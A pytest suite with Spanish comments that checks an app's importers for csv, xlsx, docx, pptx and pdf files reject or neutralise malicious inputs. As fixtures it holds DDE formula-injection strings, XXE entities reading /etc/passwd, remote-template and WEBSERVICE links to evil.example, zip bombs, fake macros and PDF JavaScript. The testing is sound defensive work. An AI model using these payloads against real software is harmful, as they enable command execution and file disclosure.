"""ART2-013 / ART2-018: importar csv/tsv/xlsx/docx/pptx/pdf con límites previos; macros, enlaces externos, XXE y zip bombs no hacen nada.
Todos los archivos se fabrican aquí (temporales, sin red). Ningún test abre un archivo real del usuario."""
import io
import zipfile

import pytest

from app.artifacts import importers
from app.artifacts.importers import ImportRejected, import_file
from app.artifacts.kinds import sheet as sh


def _rewrite(data: bytes, add: dict | None = None, patch: dict | None = None) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(data)) as zin, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zout:
        for i in zin.infolist():
            b = zin.read(i.filename)
            if patch and i.filename in patch:
                b = patch[i.filename](b)
            zout.writestr(i.filename, b)
        for k, v in (add or {}).items():
            zout.writestr(k, v)
    return out.getvalue()


def _xlsx(build) -> bytes:
    from openpyxl import Workbook
    wb = Workbook()
    build(wb)
    b = io.BytesIO()
    wb.save(b)
    return b.getvalue()


def _basic(wb):
    ws = wb.active
    ws.title = "Datos"
    ws.append(["Mes", "Importe", "Total"])
    ws.append(["2026-01", 10, "=B2*2"])
    ws.append(["2026-02", 20, "=SUM(B2:B3)"])
    w2 = wb.create_sheet("Resumen")
    w2["A1"] = "=Datos!B3+1"
    w2["A2"] = '=WEBSERVICE("http://evil.example/x")'
    w2["A3"] = "=cmd|' /C calc'!A0"
    w2["B1"] = "=Datos!C3"


# ───── csv / tsv ─────
def test_csv_con_limites_y_sin_inyeccion():
    r = import_file("gastos.csv", "a;b;c\n1;2,5;=SUM(A2:A2)\n=cmd|' /C calc'!A0;007;x\n".encode())
    c = r["content"]
    assert c["rows"][0] == ["a", "b", "c"] and c["rows"][1][0] == 1 and c["rows"][1][2] == "=SUM(A2:A2)"
    assert c["rows"][2][0].startswith("'=cmd") and c["rows"][2][1] == "007"
    assert any(d["code"] == "unsupported_formula" for d in r["report"]["dropped"]) and r["report"]["untrusted"] is True
    assert sh.Sheet().validate(c)
    t = import_file("a.tsv", b"x\ty\n1\t2\n")
    assert t["content"]["rows"] == [["x", "y"], [1, 2]]


def test_csv_se_recorta_a_la_hoja_con_informe_y_rechaza_binarios_y_enormes():
    big = "\n".join(",".join(str(i) for i in range(40)) for _ in range(600)).encode()
    r = import_file("big.csv", big)
    assert len(r["content"]["rows"]) == 500 and r["content"]["columns"] == 26 and "truncated" in r["report"]["warnings"][0]["code"]
    with pytest.raises(ImportRejected) as e:
        import_file("x.csv", b"a,b\x00\x01\n")
    assert e.value.code == "binary"
    with pytest.raises(ImportRejected) as e:
        import_file("x.csv", b"a," * (6 * 1024 * 1024))
    assert e.value.code == "too_large"
    with pytest.raises(ImportRejected):
        import_file("x.exe", b"MZ")


# ───── xlsx ─────
def test_xlsx_pestanas_formulas_y_formulas_no_soportadas():
    r = import_file("libro.xlsx", _xlsx(_basic))
    s = r["content"]["sheets"]
    assert [x["name"] for x in s] == ["Datos", "Resumen"] and r["type"] == "sheet"
    assert s[0]["rows"][1][2] == "=B2*2" and s[1]["rows"][0][0] == "=Datos!B3+1"
    assert s[1]["rows"][1][0].startswith("'=WEBSERVICE") and s[1]["rows"][2][0].startswith("'=cmd")      # sin valor en caché: texto inerte
    assert sum(d["code"] == "unsupported_formula" for d in r["report"]["dropped"]) == 2
    from app.artifacts import sheet_engine as E
    v = E.evaluate_book(r["content"])["sheets"]
    assert v[0]["values"][2][2] == 30 and v[1]["values"][0][0] == 21 and v[1]["values"][1][0].startswith("=WEBSERVICE")


def test_xlsx_con_macro_y_enlace_externo_se_importa_sin_ejecutar_nada():
    data = _xlsx(_basic)
    evil = _rewrite(data, add={
        "xl/vbaProject.bin": b"\xd0\xcf\x11\xe0 macro",
        "xl/externalLinks/externalLink1.xml": b'<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>',
        "xl/externalLinks/_rels/externalLink1.xml.rels": b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="file:///C:/secreto.xlsx" TargetMode="External"/></Relationships>',
        "xl/connections.xml": b"<connections/>"})
    r = import_file("evil.xlsm", evil)
    codes = {d["code"] for d in r["report"]["dropped"]}
    assert {"macro", "external_link", "external_data"} <= codes
    assert [x["name"] for x in r["content"]["sheets"]] == ["Datos", "Resumen"]
    assert "vba" not in str(r["content"]).lower() and "secreto" not in str(r["content"])
    assert any(w["code"] == "macro_format" for w in r["report"]["warnings"])


def test_xlsx_rechaza_xxe_zip_bomb_cifrado_y_corrupto():
    data = _xlsx(_basic)
    xxe = _rewrite(data, patch={"xl/workbook.xml": lambda b: b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/passwd">]>' + b.split(b"?>", 1)[-1]})
    with pytest.raises(ImportRejected) as e:
        import_file("x.xlsx", xxe)
    assert e.value.code == "xxe"
    bomb = _rewrite(data, add={"xl/worksheets/bomba.xml": b"\x00" * (45 * 1024 * 1024)})
    assert len(bomb) < 1024 * 1024
    with pytest.raises(ImportRejected) as e:
        import_file("x.xlsx", bomb)
    assert e.value.code == "zip_bomb"
    ratio = _rewrite(data, add={"xl/media/x.bin": b"A" * (20 * 1024 * 1024)})
    with pytest.raises(ImportRejected) as e:
        import_file("x.xlsx", ratio)
    assert e.value.code == "zip_bomb"
    with pytest.raises(ImportRejected) as e:
        import_file("x.xlsx", b"PK\x03\x04" + b"basura" * 50)
    assert e.value.code == "corrupt"
    with pytest.raises(ImportRejected) as e:
        import_file("x.xlsx", b"x" * (21 * 1024 * 1024))
    assert e.value.code == "too_large"
    utf16 = _rewrite(data, patch={"xl/workbook.xml": lambda b: b.decode("utf-8").encode("utf-16")})
    with pytest.raises(ImportRejected):
        import_file("x.xlsx", utf16)


def test_xlsx_entradas_con_cabecera_mentirosa_se_acotan_al_leer():
    """La lectura cuenta bytes reales, no la cabecera: una entrada que descomprime más de lo declarado se corta."""
    from app.artifacts.importers import common as C
    data = _xlsx(_basic)
    zf = C.open_zip(data)
    with pytest.raises(ImportRejected):
        C.read_part(zf, "xl/workbook.xml", limit=10)


def test_xlsx_limites_de_pestanas_y_nombres():
    def many(wb):
        wb.active.title = "A"
        for i in range(15):
            wb.create_sheet(f"S{i}")
        wb["S0"]["A1"] = "='A'!A1"
    r = import_file("m.xlsx", _xlsx(many))
    assert len(r["content"]["sheets"]) == 12 and any(w["code"] == "truncated" for w in r["report"]["warnings"])


def test_xlsx_fechas_se_marcan_como_columna_de_fecha():
    import datetime as dt

    def f(wb):
        ws = wb.active
        ws.append(["Dia", "N"])
        ws.append([dt.date(2026, 1, 5), 1])
        ws.append([dt.date(2026, 2, 5), 2])
    r = import_file("f.xlsx", _xlsx(f))
    s = r["content"]["sheets"][0]
    assert s["rows"][1][0] == "2026-01-05" and s["cols"][0] == {"type": "date"} and s["header_rows"] == 1


def test_lo_importado_pasa_por_el_export_verificado():
    r = import_file("libro.xlsx", _xlsx(_basic))
    from app.artifacts.store import ArtifactStore
    import tempfile
    from pathlib import Path
    with tempfile.TemporaryDirectory() as d:
        st = ArtifactStore(Path(d))
        a = st.create(r["type"], r["title"], r["content"])
        data, _, _ = st.export(a["id"], "xlsx")
        from openpyxl import load_workbook
        wb = load_workbook(io.BytesIO(data))
        assert wb["Resumen"]["A2"].data_type == "s" and wb["Datos"]["C2"].value == "=B2*2"


# ───── docx / pptx / pdf (ART2-018) ─────
def _docx() -> bytes:
    docx = pytest.importorskip("docx")
    d = docx.Document()
    d.add_heading("Informe", 1)
    d.add_paragraph("Hola mundo  con control")
    d.add_paragraph("uno", style="List Bullet")
    d.add_paragraph("dos", style="List Bullet")
    t = d.add_table(rows=2, cols=2)
    t.cell(0, 0).text, t.cell(0, 1).text, t.cell(1, 0).text, t.cell(1, 1).text = "a", "b", "1", "2"
    b = io.BytesIO()
    d.save(b)
    return b.getvalue()


def test_docx_a_documento_con_informe():
    r = import_file("informe.docx", _docx())
    bl = r["content"]["blocks"]
    assert r["type"] == "docs" and bl[0] == {"type": "heading", "level": 1, "text": "Informe"}
    assert bl[1]["text"] == "Hola mundo  con control" and bl[2] == {"type": "list", "ordered": False, "items": ["uno", "dos"]}
    assert bl[3]["type"] == "table" and bl[3]["header"] == ["a", "b"] and bl[3]["rows"] == [["1", "2"]]


def test_docx_con_macro_plantilla_remota_y_xxe_no_tiene_efectos():
    evil = _rewrite(_docx(), add={
        "word/vbaProject.bin": b"macro",
        "word/_rels/settings.xml.rels": b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" '
        b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>'})
    r = import_file("evil.docm", evil)
    codes = {d["code"] for d in r["report"]["dropped"]}
    assert {"macro", "external_link"} <= codes and "evil.example" not in str(r["content"])
    xxe = _rewrite(_docx(), patch={"word/document.xml": lambda b: b'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]>' + b.split(b"?>", 1)[-1]})
    with pytest.raises(ImportRejected) as e:
        import_file("x.docx", xxe)
    assert e.value.code == "xxe"


def test_pptx_a_presentacion():
    pptx = pytest.importorskip("pptx")
    p = pptx.Presentation()
    s = p.slides.add_slide(p.slide_layouts[0])
    s.shapes.title.text, s.placeholders[1].text = "Portada", "Subtítulo"
    s2 = p.slides.add_slide(p.slide_layouts[1])
    s2.shapes.title.text = "Puntos"
    s2.placeholders[1].text_frame.text = "uno"
    s2.placeholders[1].text_frame.add_paragraph().text = "dos"
    s2.notes_slide.notes_text_frame.text = "nota"
    b = io.BytesIO()
    p.save(b)
    r = import_file("deck.pptx", b.getvalue())
    sl = r["content"]["slides"]
    assert r["type"] == "slides" and sl[0]["layout"] == "title" and sl[0]["subtitle"] == "Subtítulo"
    assert sl[1]["bullets"] == ["uno", "dos"] and sl[1]["notes"] == "nota"


def test_pdf_escaneado_y_con_texto_y_cifrado():
    pypdf = pytest.importorskip("pypdf")
    w = pypdf.PdfWriter()
    w.add_blank_page(200, 200)
    b = io.BytesIO()
    w.write(b)
    r = import_file("scan.pdf", b.getvalue())
    assert r["type"] == "docs" and any(x["code"] == "scanned_pdf" for x in r["report"]["warnings"])
    w2 = pypdf.PdfWriter()
    w2.add_blank_page(100, 100)
    w2.encrypt("secreto")
    b2 = io.BytesIO()
    w2.write(b2)
    with pytest.raises(ImportRejected) as e:
        import_file("c.pdf", b2.getvalue())
    assert e.value.code == "encrypted"
    with pytest.raises(ImportRejected):
        import_file("x.pdf", b"no soy un pdf")
    js = pypdf.PdfWriter()
    js.add_blank_page(100, 100)
    js.add_open_action(pypdf.actions.JavaScript("app.alert('x')"))
    b3 = io.BytesIO()
    js.write(b3)
    r3 = import_file("js.pdf", b3.getvalue())
    assert any(d["code"] == "javascript" for d in r3["report"]["dropped"])


# ───── ruta HTTP: /values e /import ─────
@pytest.fixture
def client(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    monkeypatch.setenv("ANDROMEDA_DATA_DIR", str(tmp_path / "datos"))
    monkeypatch.setenv("ANDROMEDA_WORKSPACE", str(tmp_path / "ws"))
    (tmp_path / "ws").mkdir()
    from app import create_app
    app = create_app()
    with TestClient(app, base_url="http://127.0.0.1:8771", headers={"X-Andromeda-Token": app.state.session_token, "Origin": "http://127.0.0.1:8771"}) as c:
        yield c


def test_values_cache_etag_409_y_sin_guard_de_descarga(client, monkeypatch):
    a = client.post("/api/art", json={"type": "sheet", "title": "p", "template": "presupuesto3"}).json()
    r = client.get(f"/api/art/{a['id']}/values", params={"rev": a["revision"]})
    assert r.status_code == 200 and "immutable" in r.headers["cache-control"]
    d = r.json()
    assert d["revision"] == a["revision"] and d["sheets"][2]["values"][3][1] == 1580
    r2 = client.get(f"/api/art/{a['id']}/values", params={"rev": a["revision"]}, headers={"If-None-Match": r.headers["etag"]})
    assert r2.status_code == 304
    assert client.get(f"/api/art/{a['id']}/values", params={"rev": 99}).status_code == 409
    assert client.get(f"/api/art/{a['id']}/values", params={"sheet": "gastos"}).json()["sheets"][0]["name"] == "Gastos"
    assert client.get(f"/api/art/{a['id']}/values", params={"sheet": "nada"}).status_code == 404
    # no pasa por el puente de salida (export sí): si el puente bloqueara todo, /values sigue funcionando
    from app.core import egress_bridge
    monkeypatch.setattr(egress_bridge.bridge(), "guard_download", lambda *x, **k: (_ for _ in ()).throw(AssertionError("guard")), raising=False)
    assert client.get(f"/api/art/{a['id']}/values").status_code == 200
    # tras editar cambia la revisión y se recalcula
    p = client.post(f"/api/art/{a['id']}/patch", json={"base_revision": a["revision"], "ops": [{"op": "cell_set", "ref": "Ingresos!C2", "value": 2000}]}).json()
    v = client.get(f"/api/art/{a['id']}/values", params={"rev": p["revision"]}).json()
    assert v["sheets"][0]["values"][5][2] == 4000
    doc = client.post("/api/art", json={"type": "docs", "title": "d", "template": None})
    if doc.status_code == 200:
        assert client.get(f"/api/art/{doc.json()['id']}/values").status_code == 400


def _imp(client, name, data, **k):
    import base64
    return client.post("/api/art/import", json={"name": name, "data_b64": base64.b64encode(data).decode(), **k})


def test_import_ruta_crea_artefacto_y_rechaza(client):
    r = _imp(client, "libro.xlsx", _xlsx(_basic))
    assert r.status_code == 200, r.text
    j = r.json()
    assert j["artifact"]["type"] == "sheet" and j["report"]["dropped"]
    assert client.get(f"/api/art/{j['artifact']['id']}").json()["content"]["sheets"][0]["name"] == "Datos"
    d = _imp(client, "libro.xlsx", _xlsx(_basic), dry=True)
    assert d.status_code == 200 and "artifact" not in d.json()
    bad = _imp(client, "x.xlsx", b"PK\x03\x04" + b"zz" * 10)
    assert bad.status_code == 422 and bad.json()["error"] == "corrupt"
    assert _imp(client, "x.exe", b"MZ").status_code == 422
    assert client.post("/api/art/import", json={"name": "x.csv", "data_b64": "!!no-base64"}).status_code == 422
    assert _imp(client, "x.csv", b"a" * (21 * 1024 * 1024)).status_code == 413
